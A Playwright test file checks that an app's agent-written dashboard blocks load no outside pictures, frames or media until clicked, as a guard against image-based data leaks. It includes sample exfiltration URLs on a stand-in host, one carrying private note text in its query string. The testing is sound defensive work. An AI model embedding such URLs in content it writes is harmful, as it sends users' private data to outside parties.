import { expect, test } from "@playwright/test";
import catalogue from "../src/blocks/catalogue.json" with { type: "json" };
import { goSection } from "./support/menu";
import { calls, mockTauri } from "./support/tauri";

// vb-bl-imgexfil-H1 (d237): the stub probe in a real browser. A dashboard holding every block type, plus
// pictures whose addresses carry note text, asks the network for nothing; a click on one asks the app's
// core for that one address. Every outside address is caught here and aborted, so none is ever reached.

const LEAK = "https://probe.invalid/p.png?d=my%20bank%20note";
const DATA = "data:image/gif;base64,R0lGODlhAQABAIAAAP///wAAACH5BAEAAAAALAAAAAABAAEAAAICRAEAOw==";
const BLOCKS = [
  { block_type: "image", fields: { src: LEAK, alt: "chart" } },
  { block_type: "gallery", fields: { images: [{ src: "https://probe.invalid/g1.png", alt: "a" }] } },
  { block_type: "embed", fields: { kind: "video", url: "https://probe.invalid/v", title: "Talk", thumbnail: "https://probe.invalid/t.jpg" } },
  { block_type: "text", fields: { body: "![i](https://probe.invalid/md.png)" } },
  ...(catalogue.blocks as { type: string; example: unknown }[]).map((b) => ({ block_type: b.type, fields: b.example })),
].map((b, i) => ({ id: 100 + i, tab: 1, pinned: false, origin: "agent", user_edited: false, ...b }));

test("no picture, frame, media or preview is fetched until it is clicked", async ({ page }) => {
  const outside: string[] = [];
  await page.route(/^https?:\/\/(?!(localhost|127\.0\.0\.1)[:/])/, (route) => {
    outside.push(route.request().url());
    return route.abort();
  });
  await mockTauri(page, {
    agent_state: { state: "idle", badge: 0 },
    agent_dashboard_get: { tabs: [{ id: 1, name: "Notes", position: 0 }], blocks: BLOCKS },
    block_image_load: DATA,
  });
  await page.goto("/");
  await goSection(page, "Dashboard");
  for (const b of BLOCKS) {
    const el = page.locator(`[data-block-id="${b.id}"]`);
    await expect(el, b.block_type).toBeAttached();
    await el.scrollIntoViewIfNeeded();
  }
  await page.waitForTimeout(500);
  expect(outside).toEqual([]);
  expect(await calls(page, "block_image_load")).toEqual([]);

  const picture = page.locator('[data-block-id="100"]');
  await picture.getByRole("button", { name: "Load picture from probe.invalid" }).click();
  await expect(picture.locator("img")).toHaveAttribute("src", DATA);
  expect((await calls(page, "block_image_load")).map((c) => c.args)).toEqual([{ url: LEAK }]);
  expect(outside).toEqual([]);
});
